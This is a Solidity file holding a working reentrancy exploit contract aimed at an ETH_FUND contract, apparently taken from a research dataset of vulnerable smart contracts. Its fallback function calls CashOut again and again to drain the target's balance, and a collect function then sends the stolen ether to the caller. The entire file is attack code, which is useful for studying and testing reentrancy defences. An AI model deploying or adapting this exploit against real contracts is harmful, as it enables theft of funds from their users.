pragma solidity ^0.4.24;

import "../dataset/reentrancy/0x941d225236464a25eb18076df7da6a91d0f95e9e.sol";

contract Attacker {
    ETH_FUND public target;
    uint public amount;
    uint public count;

    constructor(address _target) public {
        target = ETH_FUND(_target);
    }

    // Step 1: deposit in its own transaction/block (sets lastBlock)
    function deposit() public payable {
        amount = msg.value;
        target.Deposit.value(msg.value)();
    }

    // Step 2: in a later block, start the reentrant drain
    function attack() public {
        target.CashOut(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (count < 5 && address(target).balance >= amount) {
            count++;
            target.CashOut(amount);
        }
    }
}
